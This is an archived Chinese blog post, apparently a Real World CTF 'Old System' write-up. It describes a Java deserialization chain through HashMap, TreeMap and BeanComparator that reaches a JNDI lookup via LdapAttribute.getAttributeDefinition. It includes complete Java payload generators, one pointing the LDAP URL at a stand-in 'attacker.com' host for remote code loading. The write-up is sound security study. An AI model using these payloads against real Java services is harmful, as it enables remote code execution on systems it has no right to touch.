---
title: Real Wolrd CTF Old System New Getter Jndi Gadget | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/real-wolrd-ctf-old-system-new-getter-jndi-gadget
published_at: '2021-01-14'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- JNDI
- CTF
summary: 昨天晚上看了长亭的一篇Real Wolrd CTF 3rd Writeup | Old System 推文，觉得很有意思，自己研究下。
license: 版权归原作者所有
content_hash: sha256:0a3f6038779c926e9f05625d64ea6b58afe94169224a94daea8005f416ec2ef8
---

> **原文标题**：Real Wolrd CTF Old System New Getter Jndi Gadget | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/real-wolrd-ctf-old-system-new-getter-jndi-gadget>
> **发布日期**：2021-01-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# Real Wolrd CTF Old System New Getter Jndi Gadget

昨天晚上看了长亭的一篇Real Wolrd CTF 3rd Writeup | Old System 推文，觉得很有意思，自己研究下。

Y4er2021年1月14日4 分钟阅读

[#JNDI](/tags/JNDI/)[#CTF](/tags/CTF/)

文章目录

[挖掘过程](#挖掘过程)[POC](#poc)[参考](#参考)

昨天晚上看了长亭的一篇[Real Wolrd CTF 3rd Writeup | Old System](https://mp.weixin.qq.com/s?__biz=MzIwMDk1MjMyMg==&mid=2247486102&idx=1&sn=73c28a27bce548a4b9eebe3bada08c39) 推文，觉得很有意思，自己研究下。

## 挖掘过程

概述： 从HashMap触发TreeMap的get()从而进入到compare()。

![image.png](./images/01.webp)

web.xml中声明了servlet路由，在其代码中进行了反序列化

![image.png](./images/02.webp)

而`this.appClassLoader`将反序列化能用的类限制在jdk标准库和classpath中。

![image.png](./images/03.webp)

其中cc库为2.1没有InvokerTransformer或InstantiateTransformer。

![image.png](./images/04.webp)

cc库走不通，看cb库 `org.apache.commons.beanutils.BeanComparator`，很明显可以调用任意对象的getter方法。

![image.png](./images/05.webp)

在yso中是使用`PriorityQueue`来自动进入compare方法中，而目标环境是jdk1.4，没有`PriorityQueue`类。低版本的jdk肯定有对`PriorityQueue`自动排序队列的另一种实现，即如下调用栈

```
java.util.HashMap#readObject
java.util.HashMap#putForCreate
java.util.HashMap#eq
java.util.AbstractMap#equals
java.util.TreeMap#get
java.util.TreeMap#getEntry
            org.apache.commons.beanutils.BeanComparator#compare
```

通过TreeMap的get()方法触发getEntry()从而触发compare()

![image.png](./images/06.webp)

![image.png](./images/07.webp)

![image.png](./images/08.webp)

我这里使用的是jdk1.8的代码，大差不差最后都能触发compare()。那么现在的关键点就在于如何触发TreeMap.get()。

在HashMap反序列化时会调用到`putForCreate()`：

![image.png](./images/09.webp)

图来自原文

putForCreate用于判断hash是否一致，可以通过构造值一样但引用地址不一样的两个对象来解决。

```
TreeMap treeMap1 = new TreeMap(comparator);
treeMap1.put(payloadObject, "aaa");
TreeMap treeMap2 = new TreeMap(comparator);
treeMap2.put(payloadObject, "aaa");
HashMap hashMap = new HashMap();
hashMap.put(treeMap1, "bbb");
hashMap.put(treeMap2, "ccc");
```

这样就完成了从反序列化入口`readObject()`到`BeanComparator.compare()`的调用。

现在的问题就是找到RCE的最终点。而在`org.apache.commons.beanutils.BeanComparator`中是可以调用任意getter方法的，通过`PropertyUtils.getProperty()`。

而`TemplatesImpl`和`JdbcRowSetImpl`在jdk1.4的版本里都是没有的。作者挖到了一条新链，直接贴调用栈

```
com.sun.jndi.ldap.LdapAttribute#getAttributeDefinition
-> javax.naming.directory.InitialDirContext#getSchema(javax.naming.Name)
-> com.sun.jndi.toolkit.ctx.PartialCompositeDirContext#getSchema(javax.naming.Name)
-> com.sun.jndi.toolkit.ctx.ComponentDirContext#p_getSchema
-> com.sun.jndi.toolkit.ctx.ComponentContext#p_resolveIntermediate
-> com.sun.jndi.toolkit.ctx.AtomicContext#c_resolveIntermediate_nns
-> com.sun.jndi.toolkit.ctx.ComponentContext#c_resolveIntermediate_nns
-> com.sun.jndi.ldap.LdapCtx#c_lookup
-> RCE
```

贴一下图，通过传入property为`attributeDefinition`来触发`com.sun.jndi.ldap.LdapAttribute#getAttributeDefinition`，而在这个类的调用过程中进行了lookup()。

![image.png](./images/10.webp)

![image.png](./images/11.webp)

![image.png](./images/12.webp)

![image.png](./images/13.webp)

![image.png](./images/14.webp)

这里直接跳转lookup的底层实现进行jndi查询。

## POC

不仅仅适用于jdk1.4，在1.8也测试成功。利用场景在**有任意的getter方法调用**。

CTF的题解payload

```java
import org.apache.commons.beanutils.BeanComparator;
import javax.naming.CompositeName;
import java.io.FileOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.TreeMap;
public class PayloadGenerator {
public static void main(String[] args) throws Exception {
        String ldapCtxUrl = "ldap://attacker.com:1389";
        Class ldapAttributeClazz = Class.forName("com.sun.jndi.ldap.LdapAttribute");
        Constructor ldapAttributeClazzConstructor = ldapAttributeClazz.getDeclaredConstructor(
new Class[] {String.class});
        ldapAttributeClazzConstructor.setAccessible(true);
        Object ldapAttribute = ldapAttributeClazzConstructor.newInstance(
new Object[] {"name"});
        Field baseCtxUrlField = ldapAttributeClazz.getDeclaredField("baseCtxURL");
        baseCtxUrlField.setAccessible(true);
        baseCtxUrlField.set(ldapAttribute, ldapCtxUrl);
        Field rdnField = ldapAttributeClazz.getDeclaredField("rdn");
        rdnField.setAccessible(true);
        rdnField.set(ldapAttribute, new CompositeName("a//b"));
// Generate payload
        BeanComparator comparator = new BeanComparator("class");
        TreeMap treeMap1 = new TreeMap(comparator);
        treeMap1.put(ldapAttribute, "aaa");
        TreeMap treeMap2 = new TreeMap(comparator);
        treeMap2.put(ldapAttribute, "aaa");
        HashMap hashMap = new HashMap();
        hashMap.put(treeMap1, "bbb");
        hashMap.put(treeMap2, "ccc");
        Field propertyField = BeanComparator.class.getDeclaredField("property");
        propertyField.setAccessible(true);
        propertyField.set(comparator, "attributeDefinition");
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("object.ser"));
        oos.writeObject(hashMap);
        oos.close();
    }
}
```

在jdk1.8中可以用下面的，只构造了后半截，TreeMap的部分需要具体问题具体分析，只要可以调用`getAttributeDefinition`即可。

```java
package com.test;

import javax.naming.CompositeName;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.Method;

public class Main {

    public static void main(String[] args) {
        try {
            String ldapCtxUrl = "ldap://localhost:1389";
            Class ldapAttributeClazz = Class.forName("com.sun.jndi.ldap.LdapAttribute");

            Constructor ldapAttributeClazzConstructor = ldapAttributeClazz.getDeclaredConstructor(
                    new Class[]{String.class});
            ldapAttributeClazzConstructor.setAccessible(true);
            Object ldapAttribute = ldapAttributeClazzConstructor.newInstance(
                    new Object[]{"name"});

            Field baseCtxUrlField = ldapAttributeClazz.getDeclaredField("baseCtxURL");
            baseCtxUrlField.setAccessible(true);
            baseCtxUrlField.set(ldapAttribute, ldapCtxUrl);

            Field rdnField = ldapAttributeClazz.getDeclaredField("rdn");
            rdnField.setAccessible(true);
            rdnField.set(ldapAttribute, new CompositeName("a//b"));

            Method getAttributeDefinitionMethod = ldapAttributeClazz.getMethod("getAttributeDefinition", new Class[]{});
            getAttributeDefinitionMethod.setAccessible(true);
            getAttributeDefinitionMethod.invoke(ldapAttribute, new Object[]{});
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

![image.png](./images/15.webp)

## 参考

1. <https://github.com/voidfyoo/rwctf-2021-old-system/tree/main/writeup>
2. <https://ctftime.org/task/14500>
3. [Real Wolrd CTF 3rd Writeup | Old System](https://mp.weixin.qq.com/s?__biz=MzIwMDk1MjMyMg==&mid=2247486102&idx=1&sn=73c28a27bce548a4b9eebe3bada08c39)

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Apache Flink CVE-2020-17518/17519 读写反序列化**](/posts/apache-flink-cve-2020-17518-17519-rce/)

[下一篇 →**Blockdlls 防止EDR的DLL注入我的恶意进程**](/posts/blockdlls/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年8月27日3 分钟阅读

## [网鼎杯2022 BadBean Hessian2反序列化](/posts/wangdingbei-badbean-hessian2/)

所以要找一个触发tostring的，给的版本是dubbo-2.7.14.jar，这个版本有一个任意tostring调用CVE-2021-43297 见。

[#CTF](/tags/CTF/)[#Java](/tags/Java/)[#Hessian](/tags/Hessian/)

[→](/posts/wangdingbei-badbean-hessian2/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2021年10月20日4 分钟阅读

## [利用本地Factory绕过jdk高版本限制进行jndi注入](/posts/use-local-factory-bypass-jdk-to-jndi/)

oracle在jdk8u121使用trustURLCodebase限制了rmi对于codebase的远程加载，但是可以使用ldap绕过，但是8u191之后ldap同样不能使用。由此本文展开对于8u191之后的jndi注入的利用。

[#JNDI](/tags/JNDI/)

[→](/posts/use-local-factory-bypass-jdk-to-jndi/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2021年1月27日3 分钟阅读

## [WebLogic CVE-2021-2109 JNDI RCE](/posts/weblogic-cve-2021-2109-jndi-rce/)

分析 consolejndi.portal中存在JNDIBindingPageGeneral jndi绑定的东西。

[#Java](/tags/Java/)[#JNDI](/tags/JNDI/)[#CVE](/tags/CVE/)

[→](/posts/weblogic-cve-2021-2109-jndi-rce/)
